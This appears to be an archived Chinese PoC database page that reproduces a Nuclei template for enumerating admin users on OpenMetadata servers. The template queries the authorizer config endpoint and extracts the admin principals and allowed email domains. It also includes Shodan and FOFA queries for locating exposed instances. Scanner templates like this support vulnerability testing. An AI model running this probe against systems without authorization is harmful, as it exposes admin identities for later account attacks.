---
title: 'openmetadata-admin-userenum: OpenMetadata - Admin User Enumeration'
cve: ''
severity: 中危
type: ''
vendor: open-metadata
product: OpenMetadata
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/configs/openmetadata-admin-userenum.yaml
biupoc_url: https://poc.biu.life/ti/5Kg0Vz9J_HuN7aso7_zRGFeMZMhLuzgBgcpkPBx8HrvNr834t4qyBlI2__nEzm9tNGh6V8v1YzufjXBq5lTSp_Gs2ZexPkXN9fnMLza1gA
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/configs/openmetadata-admin-userenum.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.2.9
- https://cve.imfht.com/poc_detail/e3d023dcb9770d2b2d98d095818d4eec2b7ecbc8
---

# openmetadata-admin-userenum: OpenMetadata - Admin User Enumeration

> 数据来源：[BiuPoC](https://poc.biu.life/ti/5Kg0Vz9J_HuN7aso7_zRGFeMZMhLuzgBgcpkPBx8HrvNr834t4qyBlI2__nEzm9tNGh6V8v1YzufjXBq5lTSp_Gs2ZexPkXN9fnMLza1gA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：OpenMetadata
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Enumerates the admin users registered on OpenMetadata server.

## PoC

```yaml
id: openmetadata-admin-userenum

info:
  name: OpenMetadata - Admin User Enumeration
  author: icarot
  severity: medium
  description: |
    Enumerates the admin users registered on OpenMetadata server.
  reference:
    - https://github.com/open-metadata/OpenMetadata
  metadata:
    verified: true
    max-request: 1
    fofa-query: title="OpenMetadata"
    shodan-query: title:"OpenMetadata"
    vendor: open-metadata
    product: openmetadata
  tags: openmetadata,open-metadata,userenum,discovery

http:
  - raw:
      - |
        GET /api/v1/system/config/authorizer HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"adminPrincipals":'
          - '"principalDomain"'
        condition: and

      - type: word
        part: content_type
        words:
          - 'application/json'

      - type: status
        status:
          - 200

    extractors:
      - type: json
        json:
          - '"adminUser: " + ( .adminPrincipals[] | tostring )'
          - '"principalDomain: " + .principalDomain'
          - '"allowedDomains: " + ( .allowedEmailRegistrationDomains[] | tostring )'
# digest: 4a0a00473045022013aaeb346ef8f0127a76a10ed03abd4a80171cf38abd11f31333fd088f6ed5c0022100dbe478ca1f439a7e62ada6b94d15c50530e6f08b3ff90a894fd9fbae87d90981:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_openmetadata-admin-userenum-openmetadata-admin-user-enumeration.yaml`](../../pocs/2025/2025_openmetadata-admin-userenum-openmetadata-admin-user-enumeration.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/configs/openmetadata-admin-userenum.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.2.9
- https://cve.imfht.com/poc_detail/e3d023dcb9770d2b2d98d095818d4eec2b7ecbc8
